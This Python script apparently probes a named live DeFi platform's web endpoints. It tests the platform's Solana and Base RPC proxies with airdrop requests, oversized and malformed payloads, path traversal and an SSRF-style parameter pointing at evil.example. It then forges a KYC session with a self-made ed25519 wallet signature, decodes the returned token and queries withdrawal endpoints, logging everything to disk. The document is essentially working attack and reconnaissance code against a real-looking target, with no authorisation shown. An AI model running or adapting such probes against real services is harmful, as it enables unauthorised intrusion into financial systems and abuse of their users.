#!/usr/bin/env python3
import os, re, json, time, hashlib, base64, urllib.request, urllib.error
OUT='/tmp/out5'; FILES=OUT+'/files'; os.makedirs(FILES, exist_ok=True)
LOG=open(OUT+'/out.txt','w')
def P(*a):
    s=' '.join(str(x) for x in a); print(s); LOG.write(s+'\n'); LOG.flush()
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36'
def fetch(method, url, headers=None, data=None, timeout=25):
    h={'User-Agent':UA,'Accept':'*/*'}
    if headers: h.update(headers)
    req=urllib.request.Request(url, method=method, headers=h, data=data)
    try:
        r=urllib.request.urlopen(req, timeout=timeout); body=r.read(); code=r.status; hd=r.headers
    except urllib.error.HTTPError as e:
        body=e.read(); code=e.code; hd=e.headers
    except Exception as e:
        return None, {}, b'', 'ERR '+repr(e)[:200]
    hs={}
    for k,v in hd.items(): hs.setdefault(k.lower(),[]).append(v)
    return code, hs, body, 'ok'
APP='https://app.infrastructure.finance'; API='https://api.infrastructure.finance'
def sx(hs):
    return {k:hs[k] for k in hs if k in ('server','content-type','x-ratelimit-limit','x-ratelimit-remaining','x-api-key','cf-ray','cf-cache-status','cache-control','vary','location')}
P('### DAWN PROBE5 START', time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()))
P('### A. APP solana RPC proxy')
addrs={'vault_4rX':'4rXteUmbxiXvgLqP14eQwtqkLyVNXVCBHnXyLQ9vZkSh','vault_EZ8':'EZ8sq2FNnmqQo254irAMGNp7c6B7DPuKh22SyXAwuXSn','mint_dawn':'dawn7ZUF7h7anFuEsDdAU1Y3HYwikwqNMAENZsQJdNL','addr_4X9':'4X9oEExyxYVzWzXWame931CCAF7XbgCbp9ZKg4ECW4Hi','addr_Am4':'Am4facCvkQkHjwSArPX8Jqxs1ss14XMoC8JkTV3BDG95','loopscale_prog':'1oopBoJG58DgkUVKkEzKgyG9dvRmpgeEm1AVjoHkF78'}
rpc_res={}
for nm,ad in addrs.items():
    body=json.dumps({'jsonrpc':'2.0','id':1,'method':'getAccountInfo','params':[ad,{'encoding':'base64','commitment':'confirmed'}]}).encode()
    code,hs,bb,note=fetch('POST',APP+'/api/rpc/solana/mainnet',{'Content-Type':'application/json'},body)
    P('A %-14s -> %s %s %s' % (nm, code, 'len=%d'%len(bb), json.dumps(sx(hs))[:200]))
    P('   body:', bb[:260].decode('utf-8','replace').replace('\n',' '))
    rpc_res[nm]={'addr':ad,'status':code,'headers':sx(hs),'body':bb.decode('utf-8','replace')}
    open(FILES+'/rpc-proxy-%s.json'%nm,'w').write(bb.decode('utf-8','replace'))
json.dump(rpc_res, open(FILES+'/rpc-proxy-all.json','w'))
P('### B. rpc proxy methods / abuse')
def jrpc(method, params, url=APP+'/api/rpc/solana/mainnet'):
    code,hs,bb,note=fetch('POST',url,{'Content-Type':'application/json'},json.dumps({'jsonrpc':'2.0','id':7,'method':method,'params':params}).encode())
    return code,hs,bb
for m,p in [('getVersion',[]),('getHealth',[]),('getSlot',[]),('getEpochInfo',[]),('fooBarUnknown',[])]:
    code,hs,bb=jrpc(m,p)
    P('B %-16s mainnet -> %s %s' % (m, code, bb[:300].decode('utf-8','replace').replace('\n',' ')))
code,hs,bb=jrpc('requestAirdrop',['CkDXtAhYiZEyiJve8Tm6UTrSrYZ4EB9Ybz5NBQ8uZYtX',1000000000],APP+'/api/rpc/solana/devnet')
P('B requestAirdrop devnet -> %s %s' % (code, bb[:300].decode('utf-8','replace').replace('\n',' ')))
code,hs,bb=jrpc('getVersion',[],APP+'/api/rpc/solana/devnet')
P('B getVersion devnet -> %s %s' % (code, bb[:200].decode('utf-8','replace').replace('\n',' ')))
code,hs,bb=fetch('POST',APP+'/api/rpc/solana/mainnet',{'Content-Type':'application/json'},b'{"jsonrpc":"2.0","id":1,"method":"getAccountInfo","params":["'+('A'*60000)+'"]}')
P('B oversize params -> %s len=%d %s' % (code, len(bb), bb[:200].decode('utf-8','replace').replace('\n',' ')))
code,hs,bb=fetch('POST',APP+'/api/rpc/solana/mainnet',{'Content-Type':'application/json'},b'not json')
P('B malformed json -> %s %s %s' % (code, json.dumps(sx(hs))[:150], bb[:200].decode('utf-8','replace').replace('\n',' ')))
P('### C. rpc proxy GET + path variations')
for name,m,p in [('get_main','GET','/api/rpc/solana/mainnet'),('get_q','GET','/api/rpc/solana/mainnet?method=getVersion'),('get_dev','GET','/api/rpc/solana/devnet'),('rpc_root','GET','/api/rpc'),('rpc_sol','GET','/api/rpc/solana'),('rpc_trav','POST','/api/rpc/solana/devnet/../mainnet'),('rpc_url','POST','/api/rpc/solana/mainnet?url=https://evil.example'),('rpc_other','POST','/api/rpc/solana/testnet')]:
    if m=='POST':
        code,hs,bb,note=fetch('POST',APP+p,{'Content-Type':'application/json'},b'{"jsonrpc":"2.0","id":1,"method":"getVersion","params":[]}')
    else:
        code,hs,bb,note=fetch('GET',APP+p)
    P('C %-10s %-6s %-42s -> %s %s' % (name,m,p[:42],code,bb[:200].decode('utf-8','replace').replace('\n',' ')))
P('### D. APP base RPC proxy')
for name,payload in [('eth_blockNumber',b'{"jsonrpc":"2.0","id":1,"method":"eth_blockNumber","params":[]}'),('eth_chainId',b'{"jsonrpc":"2.0","id":1,"method":"eth_chainId","params":[]}'),('eth_accounts',b'{"jsonrpc":"2.0","id":1,"method":"eth_accounts","params":[]}')]:
    code,hs,bb,note=fetch('POST',APP+'/api/rpc/base',{'Content-Type':'application/json'},payload)
    P('D %-16s -> %s %s' % (name, code, bb[:200].decode('utf-8','replace').replace('\n',' ')))
for name,p in [('base_get','/api/rpc/base'),('base_other','/api/rpc/ethereum')]:
    code,hs,bb,note=fetch('GET',APP+p)
    P('D %-12s GET %s -> %s %s' % (name, p, code, bb[:150].decode('utf-8','replace').replace('\n',' ')))
P('### E. KYC token claims')
# ed25519
Q = 2**255 - 19; L = 2**252 + 27742317777372353535851937790883648493
def _H(m): return hashlib.sha512(m).digest()
def _inv(x): return pow(x, Q-2, Q)
D = -121665 * _inv(121666) % Q; I = pow(2, (Q-1)//4, Q)
def _xrecover(y):
    xx = (y*y-1) * _inv(D*y*y+1); x = pow(xx, (Q+3)//8, Q)
    if (x*x - xx) % Q != 0: x = (x*I) % Q
    if x % 2 != 0: x = Q-x
    return x
BY = 4 * _inv(5) % Q; BX = _xrecover(BY); Bpt = [BX % Q, BY % Q]
def _ed(Pp,Qp):
    x1,y1=Pp; x2,y2=Qp; t=(x1*x2*y1*y2)%Q
    return [((x1*y2+x2*y1)*_inv(1+D*t))%Q, ((y1*y2+x1*x2)*_inv(1-D*t))%Q]
def _sm(Pp,e):
    R=[0,1]
    while e:
        if e&1: R=_ed(R,Pp)
        Pp=_ed(Pp,Pp); e>>=1
    return R
def _enc(Pp):
    x,y=Pp; b=bytearray((y | (0<<255)).to_bytes(32,'little')); b[31] |= (x&1)<<7; return bytes(b)
def _pub(seed):
    a=int.from_bytes(_H(seed)[:32],'little'); a &= (1<<254)-8; a |= (1<<254); return _enc(_sm(Bpt,a))
def _sign(seed,msg):
    h=_H(seed); a=int.from_bytes(h[:32],'little'); a &= (1<<254)-8; a |= (1<<254)
    r=int.from_bytes(_H(h[32:]+msg),'little')%L; R=_enc(_sm(Bpt,r)); A=_pub(seed)
    k=int.from_bytes(_H(R+A+msg),'little')%L; S=(r+k*a)%L
    return R+S.to_bytes(32,'little')
B58='123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz'
def b58e(b):
    n=int.from_bytes(b,'big'); s=''
    while n: n,r=divmod(n,58); s=B58[r]+s
    for x in b:
        if x==0: s='1'+s
        else: break
    return s
seed=os.urandom(32); wA=b58e(_pub(seed)); P('E wallet', wA)
code,hs,bb,note=fetch('POST',API+'/kyc/challenge',{'Content-Type':'application/json'},json.dumps({'wallet':wA}).encode())
ch=json.loads(bb); msg=ch['message']; nonce=ch['nonce']
sig=b58e(_sign(seed,msg.encode()))
code,hs,bb,note=fetch('POST',API+'/kyc/session',{'Content-Type':'application/json'},json.dumps({'wallet':wA,'level':'individual','nonce':nonce,'signature':sig}).encode())
P('E session ->', code, 'headers', json.dumps(sx(hs))[:300], 'len', len(bb))
try:
    sj=json.loads(bb); tok=sj.get('token',''); lvl=sj.get('level')
    P('E session level', lvl, 'token prefix', tok[:12], 'len', len(tok))
    parts=tok.split('.')
    for i,pt in enumerate(parts[:2]):
        pad='='*(-len(pt)%4)
        try:
            dec=base64.urlsafe_b64decode(pt+pad).decode('utf-8','replace')
            P('E jwt part%d (not signature):'%i, dec[:800])
        except Exception as e:
            P('E part%d decode err'%i, repr(e)[:100])
    open(FILES+'/kyc_session_resp.json','w').write(json.dumps({'level':lvl,'token_len':len(tok),'jwt_part0':base64.urlsafe_b64decode(parts[0]+'='*(-len(parts[0])%4)).decode('utf-8','replace'),'jwt_part1':base64.urlsafe_b64decode(parts[1]+'='*(-len(parts[1])%4)).decode('utf-8','replace')} if len(parts)>=2 else {'raw':sj}))
except Exception as e:
    P('E err', repr(e)[:200])
for name,u in [('api_status',API+'/kyc/status?wallet='+wA),('app_status',APP+'/api/infrafi/kyc/status?wallet='+wA),('api_quote',API+'/vault/withdrawals/quote?wallet='+wA+'&amount=1000000')]:
    code,hs,bb,note=fetch('GET',u)
    P('E %-10s -> %s %s' % (name, code, bb[:300].decode('utf-8','replace').replace('\n',' ')))
P('### DAWN PROBE5 DONE')
LOG.close()
